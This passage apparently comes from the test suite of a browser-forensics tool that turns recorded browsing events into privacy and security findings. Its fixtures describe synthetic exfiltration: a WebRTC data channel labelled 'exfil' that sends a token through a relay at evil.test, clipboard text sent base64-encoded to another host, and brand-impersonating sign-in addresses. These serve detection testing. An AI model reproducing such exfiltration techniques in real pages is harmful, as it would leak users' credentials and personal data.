  assert.equal(mic.label, 'microphone'); assert.equal(mic.status, 'released'); assert.equal(mic.duration_ms, 7000); assert.deepEqual(mic.sinks, ['webrtc']); assert.equal(mic.granted, true); assert.equal(mic.grant_ms - t0, 100); assert.ok(mic.simulated);
  const cam = use.find((u) => u.capture_id === 'CAP-2');
  assert.equal(cam.label, 'camera'); assert.equal(cam.status, 'live-at-case-end'); assert.equal(cam.duration_ms, 9000, 'live capture duration bounded by the last heartbeat');
  const stray = use.find((u) => u.capture_id === 'CAP-3');
  assert.equal(stray.anomaly, 'capture-without-journaled-grant');
  const geo = use.find((u) => u.capability === 'geolocation'); assert.equal(geo.watches, 1); assert.equal(geo.status, 'live-at-case-end'); assert.equal(geo.deliveries, 1);
  const grant = ind.permissions.find((p) => p.permission === 'media'); assert.equal(grant.usage.length, 2);
  assert.equal(ind.summary.captures, 3); assert.equal(ind.summary.captures_live, 2); assert.equal(ind.summary.microphone_ms, 7000);
  const obs = model.deriveObservations(m, ev, ind);
  const micObs = obs.filter((o) => o.id === 'microphone-captured'); assert.equal(micObs.length, 2);
  assert.ok(micObs.some((o) => /released after 7 s/.test(o.title) && /webrtc/.test(o.detail) && /SYNTHETIC/.test(o.detail)));
  assert.ok(micObs.some((o) => /ANOMALY/.test(o.detail) && o.weight === 'high'));
  assert.ok(obs.some((o) => o.id === 'camera-captured' && /STILL LIVE/.test(o.title)));
  assert.ok(obs.some((o) => o.id === 'location-read' && /still watching/.test(o.detail)));
  assert.ok(obs.some((o) => o.id === 'notifications-shown'));
  assert.ok(obs.some((o) => o.id === 'permission-granted' && /Observed use: microphone for 7 s \(released\); camera for 9 s \(live-at-case-end\)/.test(o.detail)), 'grant observation lists observed use');
}
console.log('case-model capability usage ok');

// Socket conversations: frames in order with decoded messages attached, per connection.
{
  const ev = [
    { event_id: 'S1', type: 'session-start', timestamp_utc: at(0) },
    { event_id: 'S2', type: 'websocket-open', timestamp_utc: at(100), tab_id: 'TAB-s', request_id: 'WS9', url: 'wss://app.example/sockjs/websocket', initiator: { type: 'script' } },
    { event_id: 'S3', type: 'websocket-handshake-response', timestamp_utc: at(120), tab_id: 'TAB-s', request_id: 'WS9', url: 'wss://app.example/sockjs/websocket', status: 101 },
    { event_id: 'S4', type: 'websocket-frame-received', timestamp_utc: at(200), tab_id: 'TAB-s', request_id: 'WS9', url: 'wss://app.example/sockjs/websocket', opcode: 1, payload_length: 30, payload: 'a["{\\"msg\\":\\"connected\\"}"]' },
    { event_id: 'S5', type: 'protocol-message', timestamp_utc: at(200), tab_id: 'TAB-s', request_id: 'WS9', transport: 'websocket', direction: 'received', protocol: 'meteor-ddp', message_type: 'connected', raw_event_id: 'S4', derived: true },
    { event_id: 'S6', type: 'websocket-frame-sent', timestamp_utc: at(300), tab_id: 'TAB-s', request_id: 'WS9', url: 'wss://app.example/sockjs/websocket', opcode: 1, payload_length: 60, payload: '["{\\"msg\\":\\"method\\",\\"method\\":\\"login\\"}"]', payload_truncated: true },
    { event_id: 'S7', type: 'protocol-message', timestamp_utc: at(300), tab_id: 'TAB-s', request_id: 'WS9', transport: 'websocket', direction: 'sent', protocol: 'meteor-ddp', message_type: 'method', method: 'login', raw_event_id: 'S6', derived: true },
    { event_id: 'S8', type: 'websocket-closed', timestamp_utc: at(900), tab_id: 'TAB-s', request_id: 'WS9', url: 'wss://app.example/sockjs/websocket' },
    { event_id: 'S9', type: 'eventsource-message', timestamp_utc: at(400), tab_id: 'TAB-s', request_id: 'R5', event_name: 'tick', sse_event_id: '1', data: '{"n":1}', data_length: 7 },
    { event_id: 'S10', type: 'session-end', timestamp_utc: at(1000) },
  ];
  const m = model.buildCaseModel({ manifest: { case_id: 'CASE-S' }, events: ev, artifacts: [] });
  const conns = model.deriveSockets(m, ev);
  assert.equal(conns.length, 2);
  const ws = conns.find((c) => c.transport === 'websocket');
  assert.equal(ws.host, 'app.example'); assert.equal(ws.handshake_status, 101); assert.equal(ws.frames.length, 2); assert.equal(ws.sent, 1); assert.equal(ws.received, 1); assert.equal(ws.truncated, 1); assert.equal(ws.duration_ms, 800); assert.equal(ws.initiator, 'script');
  assert.deepEqual(ws.protocol_list, ['meteor-ddp']); assert.equal(ws.decoded_count, 2);
  assert.equal(ws.frames[1].decoded[0].summary, 'meteor-ddp method login');
  const sse = conns.find((c) => c.transport === 'eventsource'); assert.equal(sse.frames[0].sse_event_id, '1'); assert.ok(/\[tick\]/.test(sse.frames[0].payload));
}
console.log('case-model sockets ok');

// Channels: WebRTC data channel with credential-like payload, storage token, wasm, fingerprinting, iframe message.
{
  const hook = (id, ms, name, data, extra) => Object.assign({ event_id: id, type: 'main-world-hook-event', timestamp_utc: at(ms), tab_id: 'TAB-c', origin: 'http://evil.test', page_url: 'http://evil.test/p', hook_event_name: name, hook_data: data }, extra || {});
  const ev = [
    { event_id: 'C0', type: 'session-start', timestamp_utc: at(0) },
    hook('C1', 100, 'webrtc-peer-connection', { pc_id: 'PC-1', ice_servers: [{ urls: ['turn:relay.evil.test:3478'], has_credential: true }], turn: true }),
    hook('C2', 150, 'webrtc-datachannel', { pc_id: 'PC-1', label: 'exfil', action: 'created', origin: 'local' }),
    hook('C3', 200, 'webrtc-datachannel-traffic', { pc_id: 'PC-1', label: 'exfil', direction: 'sent', count: 1, bytes: 120, sample: '{"token":"eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ2In0.c2lnbmF0dXJlc2lnbmF0dXJl"}' }),
    hook('C4', 5300, 'webrtc-stats', { pc_id: 'PC-1', bytes_sent: 4000, bytes_received: 10, selected_pair: { state: 'succeeded', remote: { address: '203.0.113.9', port: 3478, type: 'relay' } } }),
    hook('C5', 6000, 'webrtc-close', { pc_id: 'PC-1', bytes_sent: 4200, bytes_received: 10, remote: { address: '203.0.113.9', port: 3478, type: 'relay' } }),
    hook('C6', 300, 'storage-write', { store: 'localStorage', action: 'set', key: 'jwt', value_length: 80, value_hash: 'abcd', classification: 'jwt-like' }),
    hook('C7', 310, 'cookie-write', { name: 'sid', value_length: 12, value_hash: 'ef01', classification: 'plain', secure: false, samesite: 'Lax' }),
    hook('C8', 400, 'wasm-load', { how: 'instantiate', byte_length: 41, magic_ok: true, head_hash: 'h1' }),
    hook('C9', 500, 'fingerprint-probe-summary', { families: [{ family: 'canvas', count: 1, details: [] }, { family: 'webgl', count: 2, details: ['UNMASKED_RENDERER'] }, { family: 'navigator', count: 5, details: [] }], family_count: 3, strong_families: 2, likely_fingerprinting: true }),
    hook('C10', 600, 'cross-context-message', { via: 'window.postMessage', direction: 'received', origin: 'http://ad.example', source_relation: 'child-frame', classification: 'jwt-like', cross_origin: true, count: 1, bytes: 90, sample: '{"token":"eyJ..."}' }),
    hook('C11', 650, 'service-worker-register', { script_url: 'http://evil.test/sw.js', scope: '/' }),
    hook('C12', 700, 'service-worker-register-result', { outcome: 'success', scope: 'http://evil.test/' }),
    { event_id: 'C13', type: 'session-end', timestamp_utc: at(7000) },
  ];
  const m = model.buildCaseModel({ manifest: { case_id: 'CASE-C' }, events: ev, artifacts: [] });
  const ind = model.extractIndicators(m, ev); const ch = ind.channels;
  assert.equal(ch.webrtc.length, 1); const pc = ch.webrtc[0];
  assert.equal(pc.turn, true); assert.equal(pc.bytes_sent, 4200); assert.equal(pc.remote.address, '203.0.113.9'); assert.equal(pc.remote_public, true); assert.equal(pc.exfil_like, true); assert.equal(pc.closed, true); assert.equal(pc.channel_list[0].label, 'exfil');
  assert.equal(ch.storage.length, 2); assert.equal(ch.storage[1].store, 'cookie'); assert.equal(ch.storage[1].flags.samesite, 'Lax');
  assert.equal(ch.wasm.length, 1); assert.equal(ch.fingerprinting[0].likely, true); assert.equal(ch.messages[0].cross_origin, true); assert.equal(ch.service_workers[0].outcome, 'success');
  assert.equal(ind.summary.webrtc, 1); assert.equal(ind.summary.webrtc_bytes_sent, 4200); assert.equal(ind.summary.fingerprinting, 1);
  const obs = model.deriveObservations(m, ev, ind); const ids = obs.map((o) => o.id);
  for (const id of ['webrtc-datachannel-exfiltration', 'token-persisted', 'service-worker-registered', 'wasm-module-loaded', 'fingerprinting-probes', 'cross-context-message-sensitive']) assert.ok(ids.includes(id), 'observation ' + id);
  assert.equal(obs.find((o) => o.id === 'webrtc-datachannel-exfiltration').weight, 'high');
}
console.log('case-model channels ok');

// Cookies and headers: Set-Cookie, request Cookie, jar change, script write, jar snapshot; header matrix and findings.
{
  const ev = [
    { event_id: 'K0', type: 'session-start', timestamp_utc: at(0) },
    { event_id: 'K1', type: 'tab-created', timestamp_utc: at(10), tab_id: 'TAB-k', url: 'https://login.bank-example.test/' },
    { event_id: 'K2', type: 'network-response', timestamp_utc: at(100), tab_id: 'TAB-k', request_id: 'R1', url: 'https://login.bank-example.test/', mime_type: 'text/html', page_url: 'https://login.bank-example.test/', response_headers: { 'content-type': 'text/html', 'set-cookie': ['sid=abc123; Path=/; HttpOnly; SameSite=Lax', 'theme=dark; Path=/; Max-Age=86400', 'ad=x; Domain=.bank-example.test; SameSite=None'], server: 'nginx', 'x-powered-by': 'PHP/8.2', 'x-robots-tag': 'noindex', 'cache-control': 'no-store' } },
    { event_id: 'K3', type: 'network-response', timestamp_utc: at(150), tab_id: 'TAB-k', request_id: 'R2', url: 'https://tracker.ads-example.test/pixel', mime_type: 'image/gif', page_url: 'https://login.bank-example.test/', response_headers: { 'content-type': 'image/gif', 'set-cookie': 'uid=track; Domain=.ads-example.test; Path=/; Expires=Fri, 31 Dec 2027 00:00:00 GMT; SameSite=None; Secure', 'access-control-allow-origin': '*', 'access-control-allow-credentials': 'true' } },
    { event_id: 'K4', type: 'network-request', timestamp_utc: at(200), tab_id: 'TAB-k', request_id: 'R3', url: 'https://login.bank-example.test/api', request_headers: { Cookie: 'sid=abc123; theme=dark' } },
    { event_id: 'K5', type: 'network-request', timestamp_utc: at(210), tab_id: 'TAB-k', request_id: 'R4', url: 'https://cdn.other-example.test/x.js', request_headers: { cookie: 'ad=x' } },
    { event_id: 'K6', type: 'input', timestamp_utc: at(300), tab_id: 'TAB-k', page_url: 'https://login.bank-example.test/', field: { name: 'password', type: 'password', sensitive: true, value_length: 8, value_hash: 'h' } },
    { event_id: 'K7', type: 'main-world-hook-event', timestamp_utc: at(400), tab_id: 'TAB-k', page_url: 'https://login.bank-example.test/', hook_event_name: 'cookie-write', hook_data: { name: 'jwt', value_length: 90, value_hash: 'ff', classification: 'jwt-like', secure: false, samesite: 'None', path: '/' } },
    { event_id: 'K8', type: 'cookie-changed', timestamp_utc: at(500), name: 'sid', domain: 'login.bank-example.test', path: '/', secure: false, http_only: true, same_site: 'lax', session: true, value_length: 6, value_sha256: 'deadbeef', cause: 'explicit', removed: false },
    { event_id: 'K9', type: 'cookie-jar-snapshot', timestamp_utc: at(900), cookie_count: 2, cookies: [{ name: 'sid', domain: 'login.bank-example.test', path: '/', secure: false, http_only: true, same_site: 'lax', session: true, value_length: 6, value_sha256: 'deadbeef' }, { name: 'uid', domain: '.ads-example.test', path: '/', secure: true, http_only: false, same_site: 'no_restriction', session: false, expires_utc: '2027-12-31T00:00:00.000Z', value_length: 5, value_sha256: 'cafe' }] },
    { event_id: 'K10', type: 'session-end', timestamp_utc: at(1000) },
  ];
  const m = model.buildCaseModel({ manifest: { case_id: 'CASE-K' }, events: ev, artifacts: [] });
  const ind = model.extractIndicators(m, ev);
  const byName = {}; ind.cookies.forEach((c) => { byName[c.name] = c; });
  assert.equal(ind.cookies.length, 6, 'sid, theme, ad, uid, jwt and a same-named ad cookie first seen in a request to another site');
  assert.equal(byName.sid.flags.http_only, true); assert.equal(byName.sid.credential_like, true); assert.equal(byName.sid.in_jar_at_end, true); assert.deepEqual(byName.sid.sent_hosts, ['login.bank-example.test']); assert.ok(byName.sid.set_by.some((sb) => sb.how === 'response-header') && byName.sid.set_by.some((sb) => /^jar/.test(sb.how)));
  assert.equal(byName.uid.third_party, true); assert.equal(byName.uid.tracking_like, true); assert.ok(byName.uid.issues.some((x) => /third-party, persistent/.test(x)));
  const adBank = ind.cookies.find((c) => c.name === 'ad' && c.domain === 'bank-example.test'); const adOther = ind.cookies.find((c) => c.name === 'ad' && c.domain === 'cdn.other-example.test'); assert.ok(adBank.issues.some((x) => /SameSite=None without Secure/.test(x))); assert.equal(adOther.unknown_origin, true); assert.deepEqual(adOther.sent_hosts, ['cdn.other-example.test']);
  assert.equal(byName.jwt.classification, 'jwt-like'); assert.equal(byName.jwt.credential_like, true); assert.ok(byName.jwt.set_by[0].how === 'script');
  assert.equal(ind.summary.third_party_cookies, 2, 'uid and the unknown ad cookie seen on another site');
  const H = ind.headers.hosts.find((x) => x.host === 'login.bank-example.test'); assert.equal(H.credential_page, true); assert.deepEqual(H.missing, ['CSP', 'HSTS', 'framing', 'nosniff', 'Referrer-Policy']); assert.equal(H.score, 0); assert.equal(H.powered_by, 'PHP/8.2'); assert.equal(H.cache_no_store, true);
  const fids = ind.headers.findings.map((f) => f.id);
  for (const id of ['login-page-without-security-headers', 'login-page-noindex', 'server-technology-disclosed', 'cors-wildcard-with-credentials']) assert.ok(fids.includes(id), 'finding ' + id);
  const obs = model.deriveObservations(m, ev, ind); const oids = obs.map((o) => o.id);
  assert.ok(oids.includes('cookie-hygiene') && oids.includes('session-cookies-in-jar') && oids.includes('login-page-without-security-headers'));
  assert.equal(model.siteOf('a.b.example.co.uk'), 'example.co.uk'); assert.equal(model.siteOf('127.0.0.1'), '127.0.0.1');
}
console.log('case-model cookies ok');


// Redirect hops share one request id: a Set-Cookie on the redirect (no Domain attribute) belongs to the redirecting host, not to where the chain ended.
{
  const t0 = Date.parse('2026-11-13T10:00:00.000Z'); const at = (ms) => new Date(t0 + ms).toISOString();
  const hop = { tab_id: 'TAB-1', request_id: 'rc', target_session_id: null };
  const ev = [
    { ...hop, type: 'network-request', url: 'https://a.example/start', method: 'GET', request_headers: {}, timestamp_utc: at(0) },
    { ...hop, type: 'network-response-cookies', status_code: 302, set_cookie_lines: ['fromA=1; Path=/'], timestamp_utc: at(50) },
    { ...hop, type: 'network-request', url: 'https://b.example/landing', method: 'GET', request_headers: {}, redirect_response: { status: 302, url: 'https://a.example/start', headers: { location: 'https://b.example/landing' } }, timestamp_utc: at(100) },
    { ...hop, type: 'network-response-cookies', status_code: 200, set_cookie_lines: ['fromB=2; Path=/'], timestamp_utc: at(150) },
    { ...hop, type: 'network-response', url: 'https://b.example/landing', status: 200, response_headers: {}, timestamp_utc: at(160) }
  ];
  const m = model.buildCaseModel({ manifest: { case_id: 'CASE-R' }, events: ev, artifacts: [] });
  const list = model.deriveCookies(m, m.events || ev);
  const a = list.find((c) => c.name === 'fromA'); const b = list.find((c) => c.name === 'fromB');
  assert.equal(a && a.domain, 'a.example', 'Set-Cookie on the redirect is credited to the redirecting host');
  assert.equal(b && b.domain, 'b.example');
  console.log('case-model redirect cookies ok');
}

// A worker script requested in the page session and answered in the worker's session is one request in the model.
{
  const t0 = Date.parse('2026-11-13T10:00:00.000Z'); const at = (ms) => new Date(t0 + ms).toISOString();
  const ev = [
    { tab_id: 'TAB-1', target_session_id: null, type: 'network-request', request_id: 'handoff', url: 'https://w.example/worker.js', method: 'GET', request_headers: {}, timestamp_utc: at(0) },
    { tab_id: 'TAB-1', target_session_id: 'S-WORKER', type: 'network-response', request_id: 'handoff', url: 'https://w.example/worker.js', status: 200, response_headers: {}, timestamp_utc: at(50) },
    { tab_id: 'TAB-1', target_session_id: 'S-WORKER', type: 'network-complete', request_id: 'handoff', timestamp_utc: at(60) }
  ];
  const m = model.buildCaseModel({ manifest: { case_id: 'CASE-H' }, events: ev, artifacts: [] });
  const reqs = Object.values(m.requests).filter((r) => r.request_id === 'handoff');
  assert.equal(reqs.length, 1, 'one request record'); assert.equal(reqs[0].status, 200); assert.equal(reqs[0].method, 'GET');
  console.log('case-model handed-over response ok');
}
// clipboard text a page read, then sent: a Data flows row that withholds the text, and a notable observation citing the read and the request
{ const { traceEvents } = require('./trace-fixture'); const m = model.buildCaseModel({ manifest: { case_id: 'X' }, events: traceEvents, artifacts: [] }); const d = model.deriveDataFlows(m, traceEvents); const row = d.flows.find((r) => r.source.kind === 'clipboard');
  assert.ok(row && row.source.value === '' && row.source.value_length === 31 && row.host === 'grab.clip.test' && row.same_site === false && row.encoding === 'base64', JSON.stringify(row)); assert.equal(d.source_kinds.clipboard, 1);
  const rd = traceEvents.findIndex((e) => e.type === 'clipboard-read-result'); const rq = traceEvents.findIndex((e) => e.request_id === 'D7'); assert.ok(row.event_indexes.includes(rd) && row.event_indexes.includes(rq), 'the row cites the read and the request');
  const o = model.deriveObservations(m, traceEvents, model.extractIndicators(m, traceEvents)).find((x) => x.id === 'clipboard-text-sent'); assert.ok(o && o.weight === 'notable' && /read from the clipboard was sent to grab.clip.test/.test(o.title) && /different site/.test(o.detail) && /base64/.test(o.detail), JSON.stringify(o)); }
// the location handed to a page, then found in what that tab sent afterwards (simulated coordinates; city-centre caveat)
{ const t0 = Date.parse('2026-11-26T10:00:00Z'); let n = 0; const ev = (type, extra, ms, tab) => ({ event_id: 'G' + (++n), event_sequence: n, type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: tab || 'TAB-1', page_url: 'https://shop.example/store', ...extra });
  const list = [ev('session-start', {}, 0), ev('network-request', { url: 'https://early.test/g?lat=51.5074&lon=-0.1278', method: 'GET', request_id: 'Q0' }, 100), ev('geolocation-override-applied', { label: 'London, UK', latitude: 51.5074, longitude: -0.1278, accuracy: 50 }, 50),
    ev('main-world-hook-event', { hook_event_name: 'geolocation-result', hook_data: { outcome: 'success', position: { latitude: 51.5074, longitude: -0.1278, accuracy: 50 } } }, 1000),
    ev('network-request', { url: 'https://ads.tracker.test/g?lat=51.507&lng=-0.128', method: 'GET', request_id: 'Q1' }, 1500),
    ev('network-request', { url: 'https://shop.example/api/near', method: 'POST', request_id: 'Q2', post_data: '{"lat":51.5074,"lon":-0.1278}' }, 1600),
    ev('network-request', { url: 'https://other.test/x?lat=51.5074&lon=-0.1278', method: 'GET', request_id: 'Q3' }, 1700, 'TAB-2'),
    ev('network-request', { url: 'https://only.test/x?lat=51.5074', method: 'GET', request_id: 'Q4' }, 1800),
    ev('network-request', { url: 'https://longer.test/x?a=151.5074&b=0.1278', method: 'GET', request_id: 'Q5' }, 1900)];
  const m = model.buildCaseModel({ manifest: { case_id: 'G' }, events: list, artifacts: [] }); const d = model.deriveDataFlows(m, list); const geo = d.flows.filter((r) => r.source.kind === 'location');
  assert.deepEqual(geo.map((r) => r.host + ' ' + r.encoding).sort(), ['ads.tracker.test to 3 decimals', 'shop.example as given'], JSON.stringify(geo.map((r) => r.host)));
  assert.equal(d.source_kinds.location, 1); assert.equal(geo[0].source.value, '51.5074, -0.1278');
  const obs = model.deriveObservations(m, list, model.extractIndicators(m, list)).filter((o) => o.id === 'location-sent'); assert.equal(obs.length, 1, JSON.stringify(obs)); assert.equal(obs[0].weight, 'notable'); assert.match(obs[0].title, /was sent to (ads\.tracker\.test|shop\.example) and 1 other host/); assert.match(obs[0].detail, /simulated coordinates \(London, UK\)/); assert.match(obs[0].detail, /city centre/); }
// no override with these figures: not called simulated; a whole-number custom coordinate is matched exactly and 480 is not 48
{ const t0 = Date.parse('2026-11-26T10:00:00Z'); let n = 0; const ev = (type, extra, ms) => ({ event_id: 'L' + (++n), event_sequence: n, type, timestamp_utc: new Date(t0 + ms).toISOString(), tab_id: 'TAB-1', page_url: 'https://maps.example/', ...extra });
  const list = [ev('session-start', {}, 0), ev('main-world-hook-event', { hook_event_name: 'geolocation-result', hook_data: { outcome: 'success', position: { latitude: 48, longitude: 2.5, accuracy: 20 } } }, 1000), ev('network-request', { url: 'https://t.adnet.test/a?la=480&lo=2.5', method: 'GET', request_id: 'R1' }, 1200), ev('network-request', { url: 'https://t.adnet.test/b', method: 'POST', request_id: 'R2', post_data: '{"lat":48,"lng":2.5}' }, 1300)];
  const m = model.buildCaseModel({ manifest: { case_id: 'L' }, events: list, artifacts: [] }); const geo = model.deriveDataFlows(m, list).flows.filter((r) => r.source.kind === 'location'); assert.deepEqual(geo.map((r) => r.where + ' ' + r.encoding), ['in the request body as given'], JSON.stringify(geo));
  const o = model.deriveObservations(m, list, model.extractIndicators(m, list)).find((x) => x.id === 'location-sent'); assert.match(o.detail, /No simulated location with these figures was applied/); assert.ok(!/city centre/.test(o.detail)); }
console.log('case-model location ok');
// an address that names a brand without being its domain, in a sign-in context
{ const t0 = Date.parse('2026-11-26T10:00:00Z'); const ids = (url, title) => { const list = [{ event_id: 'B1', event_sequence: 1, type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, { event_id: 'B2', event_sequence: 2, type: 'tab-registered', timestamp_utc: new Date(t0 + 10).toISOString(), tab_id: 'TAB-1', url }, { event_id: 'B3', event_sequence: 3, type: 'did-navigate', timestamp_utc: new Date(t0 + 20).toISOString(), tab_id: 'TAB-1', url, page_url: url }, { event_id: 'B4', event_sequence: 4, type: 'page-title', timestamp_utc: new Date(t0 + 30).toISOString(), tab_id: 'TAB-1', title, page_url: url }]; const m = model.buildCaseModel({ manifest: { case_id: 'B' }, events: list, artifacts: [] }); return model.deriveObservations(m, list, model.extractIndicators(m, list)).filter((o) => o.id === 'brand-name-in-host'); };
  const hit = ids('https://www.amazonbusinessreviewgifts.com/rewards_login', 'Welcome To Amazon Business Review Gift'); assert.equal(hit.length, 1, 'a sign-in page whose address names Amazon'); assert.match(hit[0].title, /names Amazon but is not among the Amazon domains this recorder knows: www\.amazonbusinessreviewgifts\.com/);
  for (const [u, t] of [['https://www.pineapple.test/login', 'Sign in'], ['https://mybucket.s3.amazonaws.com/login.html', 'Login'], ['https://www.amazon.co.uk/ap/signin', 'Amazon Sign-In'], ['https://www.amazonbusinessreviewgifts.com/about', 'About us'], ['https://outlookindia.test/login', 'Login'], ['https://myapp.auth.us-east-1.amazoncognito.com/login', 'Signin'], ['https://secure.na1.adobesign.com/public/login', 'Adobe Acrobat Sign'], ['https://accounts.googlemail.com/signin', 'Sign in'], ['https://www.dhl.de/de/privatkunden/login.html', 'DHL Login'], ['https://www.fedex.com/secure-login/', 'FedEx Login'], ['https://www.ups.com/lasso/login', 'UPS Log In'], ['https://upstream.test/login', 'Sign in'], ['https://tools.usps.com/go/login', 'USPS Sign In']]) assert.deepEqual(ids(u, t).map((o) => o.title), [], u);
  // parcel carriers: an address naming DHL on a sign-in path, and a page titled as DHL on another host
  const dh = ids('https://dhl-express-redelivery.example/verify', 'Track your parcel'); assert.equal(dh.length, 1); assert.match(dh[0].title, /names DHL but is not among the DHL domains/);
  const up = ids('https://ups-parcel.example/secure', 'Delivery'); assert.equal(up.length, 1); assert.match(up[0].title, /names UPS/);
  // the brands' own sites and look-alike words are not findings (review: DHL country sites, .dhl, Korean lottery, start-ups, a university, USPS OIG)
  const all = (url, title) => { const list = [{ event_id: 'B1', event_sequence: 1, type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, { event_id: 'B2', event_sequence: 2, type: 'tab-registered', timestamp_utc: new Date(t0 + 10).toISOString(), tab_id: 'TAB-1', url }, { event_id: 'B3', event_sequence: 3, type: 'did-navigate', timestamp_utc: new Date(t0 + 20).toISOString(), tab_id: 'TAB-1', url, page_url: url }, { event_id: 'B4', event_sequence: 4, type: 'page-title', timestamp_utc: new Date(t0 + 30).toISOString(), tab_id: 'TAB-1', title, page_url: url }]; const m = model.buildCaseModel({ manifest: { case_id: 'B' }, events: list, artifacts: [] }); return model.deriveObservations(m, list, model.extractIndicators(m, list)).filter((o) => /^brand-/.test(o.id)).map((o) => o.id + ': ' + o.title); };
  for (const [u, t] of [['https://www.dhl.pl/pl/logowanie.html', 'DHL Login'], ['https://www.dhl.com.br/login', 'DHL Login'], ['https://group.dhl/en/login', 'DHL Login'], ['https://www.dhlottery.co.kr/user.do?method=login', 'Login'], ['https://shop.apc.example/login', 'APC Back-UPS Pro – Sign in'], ['https://start-ups.example/login', 'Sign in'], ['https://www.ups.edu.ec/login', 'Login'], ['https://www.uspsoig.gov/login', 'Sign in'], ['https://www.ups-scs.com/login', 'UPS Supply Chain Login'], ['https://www.roblox.com/login', 'Log in to Roblox'], ['https://www.tiktok.com/login', 'Log in | TikTok']]) assert.deepEqual(all(u, t), [], u);
  assert.deepEqual(all('https://rbcode.example/v/x', 'Log in to Roblox'), ['brand-impersonation-host: Page presents as Roblox but is served from rbcode.example']);
  assert.deepEqual(all('https://ups-tracking.example/login', 'UPS Log In'), ['brand-impersonation-host: Page presents as UPS but is served from ups-tracking.example'], 'a UPS sign-in title on an address naming UPS is one finding'); }
console.log('case-model brand name in host ok');
// a stored value matched in a WebRTC data-channel message: sent to "a WebRTC peer", never "to another site" or "requests journaled as sent"
{ const t0 = Date.parse('2026-11-26T12:00:00Z'); const list = [{ event_id: 'W1', event_sequence: 1, type: 'session-start', timestamp_utc: new Date(t0).toISOString() },
    { event_id: 'W2', event_sequence: 2, type: 'main-world-hook-event', timestamp_utc: new Date(t0 + 10).toISOString(), tab_id: 'TAB-1', page_url: 'https://shop.example/', hook_event_name: 'webrtc-datachannel-traffic', hook_data: { direction: 'sent', label: 'exfil', bytes: 40, count: 1 } },
    { event_id: 'W3', event_sequence: 3, type: 'stored-value-sent', timestamp_utc: new Date(t0 + 20).toISOString(), tab_id: 'TAB-1', source_tab_id: 'TAB-1', value_kind: 'storage', store: 'localStorage', key: 'session_token', value_length: 40, value_sha256: 'abcd', page_host: 'shop.example', where: 'in a WebRTC data-channel message', url: 'webrtc-datachannel:exfil', ref_event_id: 'W2', message_kept: false }];
  const m = model.buildCaseModel({ manifest: { case_id: 'W' }, events: list, artifacts: [] }); const flows = model.deriveDataFlows(m, list).flows; const row = flows.find((r) => r.source.kind === 'storage');
  assert.ok(row && row.host === 'a WebRTC peer' && row.peer === true && row.same_site === null, JSON.stringify(row));
  const o = model.deriveObservations(m, list, model.extractIndicators(m, list)).find((x) => x.id === 'stored-value-sent-elsewhere');
  assert.ok(o && /was sent to a WebRTC peer/.test(o.title) && o.weight === 'notable', JSON.stringify(o)); assert.match(o.detail, /peer-channel message\(s\) carried it to the connection’s peer/); assert.ok(!/site other than|journaled as they were sent/.test(o.detail), o.detail); }
console.log('case-model peer channel ok');
// a page redirect within one site (apex to www) is informational and says so; across sites it stays notable
{ const t0 = Date.parse('2026-11-26T13:00:00Z'); const mk = (from, to) => { const list = [{ event_id: 'X1', event_sequence: 1, type: 'session-start', timestamp_utc: new Date(t0).toISOString() }, { event_id: 'X2', event_sequence: 2, type: 'network-request', timestamp_utc: new Date(t0 + 10).toISOString(), tab_id: 'TAB-1', url: to, method: 'GET', request_id: 'Q1', resource_type: 'Document', redirect_response: { status: 301, url: from } }]; const m = model.buildCaseModel({ manifest: { case_id: 'X' }, events: list, artifacts: [] }); return model.deriveObservations(m, list, model.extractIndicators(m, list)).filter((o) => o.id === 'cross-origin-redirect').map((o) => o.weight + ' ' + o.title); };
  assert.deepEqual(mk('https://lure-site.example/', 'https://www.lure-site.example/'), ['info Redirect within one site: lure-site.example → www.lure-site.example']);
  assert.deepEqual(mk('https://lure-site.example/', 'https://other-site.example/'), ['notable Redirect crossed origins: lure-site.example → other-site.example']); }
console.log('case-model same-site redirect ok');
// CAPTCHA wording alone in a long document, nothing staged: still notable, and the detail says what the document looked like
{ const mk = (len) => { const ev = [{ event_id: 'L1', type: 'lure-text-detected', timestamp_utc: '2026-11-27T10:00:00.000Z', tab_id: 'TAB-l', page_url: 'https://wiki.example/wiki/Phishing', frame: 'top', families: ['fake-captcha'], matches: [{ family: 'fake-captcha', text: 'Mock prompt posing as human verification' }], text_length: len }];
    const b = model.buildCaseModel({ manifest: { case_id: 'CASE-LURE' }, events: ev, artifacts: [] }); return model.deriveObservations(b, ev).find((o) => o.id === 'fake-captcha-lure'); };
  const long = mk(45004); assert.equal(long.weight, 'notable'); assert.match(long.detail, /only lure wording in a document of 45,004 characters, and no command was put on the clipboard/);
  const short = mk(900); assert.equal(short.weight, 'notable'); assert.ok(!/only lure wording/.test(short.detail), 'a short page gets no such sentence'); }
console.log('case-model lure wording context ok');
// WebSocket addresses only the NetLog names: an address a DevTools WebSocket event names anywhere in the journal does not count
{ const ev = [{ event_id: 'W1', type: 'websocket-open', timestamp_utc: '2026-11-27T10:00:05.000Z', tab_id: 'TAB-w', url: 'wss://push.example/pipe' },
    { event_id: 'W2', type: 'netlog-websockets-not-journaled', timestamp_utc: '2026-11-27T10:00:01.000Z', urls: [{ url: 'wss://push.example/pipe', mentions: 3 }, { url: 'wss://collect.test/ws?from=shw', mentions: 3 }] },
    { event_id: 'W3', type: 'main-world-hook-event', timestamp_utc: '2026-11-27T10:00:00.500Z', tab_id: 'TAB-w', hook_event_name: 'shared-worker-created', hook_data: { url: 'https://lure.example/shw.js' } }];
  const b = model.buildCaseModel({ manifest: { case_id: 'CASE-WS' }, events: ev, artifacts: [] }); const o = model.deriveObservations(b, ev).filter((x) => x.id === 'websocket-outside-devtools');
  assert.equal(o.length, 1); assert.match(o[0].title, /^1 WebSocket address in the browser’s network log with no WebSocket record in the journal \(collect\.test\)$/); assert.match(o[0].detail, /created a SharedWorker/);
  const only = model.deriveObservations(model.buildCaseModel({ manifest: { case_id: 'CASE-WS2' }, events: [ev[0], { ...ev[1], urls: [ev[1].urls[0]] }], artifacts: [] }), [ev[0], { ...ev[1], urls: [ev[1].urls[0]] }]).filter((x) => x.id === 'websocket-outside-devtools');
  assert.equal(only.length, 0, 'an address DevTools named later is not reported'); }
console.log('case-model netlog websockets ok');

// Ordinary typed text (in the journal, matched by the model) found in a key log, inside base64 that is not aligned with
// it, base64 written backwards, base64 of base64, and written backwards; part of a key log is not reported.
{
